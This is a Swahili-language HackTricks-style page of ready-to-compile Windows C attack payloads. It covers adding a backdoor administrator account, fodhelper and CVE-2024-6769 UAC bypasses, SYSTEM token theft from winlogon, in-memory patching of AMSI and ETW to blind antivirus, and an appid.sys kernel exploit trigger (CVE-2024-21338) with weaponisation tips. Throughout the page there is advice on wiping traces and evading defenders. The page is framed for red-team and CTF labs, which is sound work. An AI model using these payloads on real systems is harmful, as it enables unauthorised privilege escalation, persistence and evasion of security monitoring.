# <span class="translation-source-anchor" id="windows-c-payloads"></span>Mizigo ya C ya Windows

{{#include ../../banners/hacktricks-training.md}}

Ukurasa huu unakusanya **vipande vidogo vya C vinavyojitegemea** vinavyofaa wakati wa kuongeza ruhusa za ndani ya Windows au baada ya unyonyaji.  Kila mzigo umeundwa uwe **rahisi kunakili na kubandika**, unahitaji tu API ya Windows / C runtime, na unaweza kukompailiwa kwa `i686-w64-mingw32-gcc` (x86) au `x86_64-w64-mingw32-gcc` (x64).

> ⚠️  Mizigo hii hudhani kwamba mchakato tayari una ruhusa za chini kabisa zinazohitajika kutekeleza kitendo (kwa mfano `SeDebugPrivilege`, `SeImpersonatePrivilege`, au muktadha wa uadilifu wa wastani kwa njia ya kukwepa UAC).  Imekusudiwa kwa **mazingira ya red-team au CTF** ambako unyonyaji wa athari umepata utekelezaji wa msimbo wa asili kiholela.

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>Ongeza mtumiaji wa msimamizi wa ndani

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>Kukwepa UAC – Utekaji wa Usajili wa `fodhelper.exe` (uadilifu wa wastani → wa juu)
Binary inayoaminika **`fodhelper.exe`** inapotekelezwa, hukagua njia ifuatayo ya usajili **bila kuchuja kitenzi cha `DelegateExecute`**.  Kwa kuweka amri yetu chini ya ufunguo huo, mshambulizi anaweza kukwepa UAC *bila* kuandika faili kwenye diski.<sup>[[1]](#references)</sup>

*Njia ya usajili inayokaguliwa na `fodhelper.exe`*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
PoC ndogo zaidi inayofungua `cmd.exe` yenye ruhusa za juu:

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*Ilijaribiwa kwenye Windows 10 22H2 na Windows 11 23H2 (viraka vya Julai 2025). Njia ya kukwepa bado inafanya kazi kwa sababu Microsoft haijarekebisha ukaguzi wa uadilifu unaokosekana kwenye njia ya `DelegateExecute`.*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>Kukwepa UAC – Uchafuzi wa Akiba ya Muktadha wa Uamilishaji (`ctfmon.exe`, CVE-2024-6769)
Uelekezaji upya wa diski + uchafuzi wa akiba ya muktadha wa uamilishaji bado hufanya kazi dhidi ya matoleo ya Windows 10/11 yaliyowekewa viraka kwa sababu `ctfmon.exe` huendeshwa kama mchakato wa UI unaoaminika wenye uadilifu wa juu, ambao hupakia kwa urahisi kutoka kwenye diski ya `C:` iliyobadilishwa utambulisho na mpigaji simu na hutumia tena uelekezaji upya wowote wa DLL ambao `CSRSS` imehifadhi kwenye akiba. Unyonyaji hufanyika hivi: elekeza upya `C:` kwenye hifadhi inayodhibitiwa na mshambulizi, weka `msctf.dll` iliyobadilishwa kwa nia ovu, zindua `ctfmon.exe` ili kupata uadilifu wa juu, kisha iombe `CSRSS` ihifadhi kwenye akiba faili ya manifest inayoelekeza upya DLL inayotumiwa na binary inayoinuliwa kiotomatiki (kwa mfano, `fodhelper.exe`) ili uzinduzi unaofuata urithi mzigo wako bila kidokezo cha UAC.<sup>[[5]](#references)</sup>

Mtiririko wa kazi wa vitendo:
1. Andaa muundo bandia wa `%SystemRoot%\System32` na unakili binary halali unayopanga kuteka (mara nyingi `ctfmon.exe`).
2. Tumia `DefineDosDevice(DDD_RAW_TARGET_PATH)` kuelekeza upya `C:` ndani ya mchakato wako, huku ukiweka `DDD_NO_BROADCAST_SYSTEM` ili mabadiliko yabaki ya ndani.
3. Weka DLL + manifest yako kwenye muundo bandia, ita `CreateActCtx/ActivateActCtx` ili kusukuma manifest kwenye akiba ya muktadha wa uamilishaji, kisha uzindue binary inayoinuliwa kiotomatiki ili ielekeze DLL iliyogeuzwa moja kwa moja kwenye shellcode yako.
4. Futa ingizo la akiba (`sxstrace ClearCache`) au washa upya kompyuta ukimaliza ili kufuta alama za mshambulizi.

<details>
<summary>C - Msaidizi wa kuchafua diski bandia + manifest (CVE-2024-6769)</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

Kidokezo cha usafishaji: baada ya kufungua SYSTEM, unapojaribu, ita `sxstrace Trace -logfile %TEMP%\sxstrace.etl` kisha `sxstrace Parse`—ukiona jina la manifest yako kwenye kumbukumbu, watetezi wanaweza kuliona pia, kwa hiyo badilisha njia kila unapotekeleza.

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>Kuanzisha ganda la SYSTEM kupitia kunakili tokeni (`SeDebugPrivilege` + `SeImpersonatePrivilege`)
Ikiwa mchakato wa sasa una haki za **zote mbili** , `SeDebug` na `SeImpersonate` (jambo la kawaida kwa akaunti nyingi za huduma), unaweza kuiba tokeni kutoka kwa `winlogon.exe`, kuinakili, na kuanzisha mchakato wenye haki za juu:

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
Kwa maelezo ya kina zaidi kuhusu jinsi inavyofanya kazi, angalia:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>Kuweka viraka vya AMSI na ETW kwenye kumbukumbu (Kukwepa ulinzi)
Injini nyingi za kisasa za AV/EDR hutegemea **AMSI** na **ETW** kukagua tabia hasidi.  Kuweka viraka kwenye violesura vyote viwili mapema ndani ya mchakato wa sasa huzuia mizigo hasidi inayotegemea hati (kwa mfano, PowerShell, JScript) kukaguliwa.<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*Kiraka kilicho hapo juu kinatumika tu ndani ya mchakato husika; ukianzisha PowerShell mpya baada ya kukitumia, itafanya kazi bila ukaguzi wa AMSI/ETW.*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>Kuunda mchakato tanzu kama Protected Process Light (PPL)
Omba kiwango cha ulinzi cha PPL kwa mchakato tanzu wakati wa kuunda kwa kutumia `STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL`. Hii ni API iliyoandikwa rasmi na itafaulu tu ikiwa picha lengwa imesainiwa kwa darasa la mtia saini lililoombwa (Windows/WindowsLight/Antimalware/LSA/WinTcb).<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

Viwango vinavyotumika mara nyingi:
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

Thibitisha matokeo kwa Process Explorer/Process Hacker kwa kuangalia safu wima ya Protection.

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>Local Service -> Kernel kupitia Smart-Hash ya `appid.sys` (`IOCTL 0x22A018`, CVE-2024-21338)
`appid.sys` hufichua kifaa (`\\.\\AppID`) ambacho IOCTL ya udumishaji wa smart-hash hukubali viashiria vya vitendaji vilivyotolewa na mtumiaji kila mpigaji anapoendesha kama `LOCAL SERVICE`; Lazarus inatumia vibaya jambo hilo kuzima PPL na kupakia viendeshi holela, hivyo timu za red team zinapaswa kuwa na kichochezi kilichoandaliwa tayari kwa matumizi ya maabara.<sup>[[6]](#references)</sup>

Maelezo ya kiutendaji:
- Bado unahitaji tokeni ya `LOCAL SERVICE`. Iibe kutoka kwa `Schedule` au `WdiServiceHost` kwa kutumia `SeImpersonatePrivilege`, kisha jifanye kuwa huduma hiyo kabla ya kufikia kifaa ili ukaguzi wa ACL ufaulu.
- IOCTL `0x22A018` inahitaji muundo wenye viashiria viwili vya callback (urefu wa swali + kitendakazi cha kusoma). Elekeza vyote viwili kwenye vijisehemu vya msimbo vya user-mode vinavyounda tokeni ya kubatilisha au kuweka ramani ya primitive za ring-0, lakini weka vihifadhi katika hali ya RWX ili KernelPatchGuard isisababishe hitilafu katikati ya mfululizo.
- Baada ya kufanikiwa, acha kujifanya kuwa mtumiaji mwingine na urejeshe kishikio cha kifaa; sasa watetezi hufuatilia vishikio visivyotarajiwa vya `Device\\AppID`, kwa hiyo kifunge mara tu baada ya kupata haki za juu.

<details>
<summary>C - Kichochezi cha msingi cha kutumia vibaya smart-hash ya `appid.sys`</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

Marekebisho madogo ya toleo lililotayarishwa kutumika kama silaha: weka ramani ya sehemu ya RWX kwa `VirtualAlloc`, nakili humo kijisehemu chako cha kunakili tokeni, weka `KernelThunk = section`, na `DeviceIoControl` ikirudisha matokeo, unapaswa kuwa SYSTEM hata chini ya PPL.

---

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Ingizo la kwanza: Karibu na kukwepa UAC bila faili (fodhelper.exe / ms-settings DelegateExecute)](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [Kukwepa AMSI kwa kuweka viraka kwenye kumbukumbu](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – kizindua kidogo cha mchakato wa PPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [Kitendakazi cha UpdateProcThreadAttribute (programu za Win32) - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [Mnyororo Mpya wa Unyonyaji Unawezesha Kukwepa UAC ya Windows](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus na Rootkit ya FudModule: Zaidi ya BYOVD kwa kutumia Athari ya Siku Sifuri kutoka kwa Msimamizi hadi kwenye Kernel](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
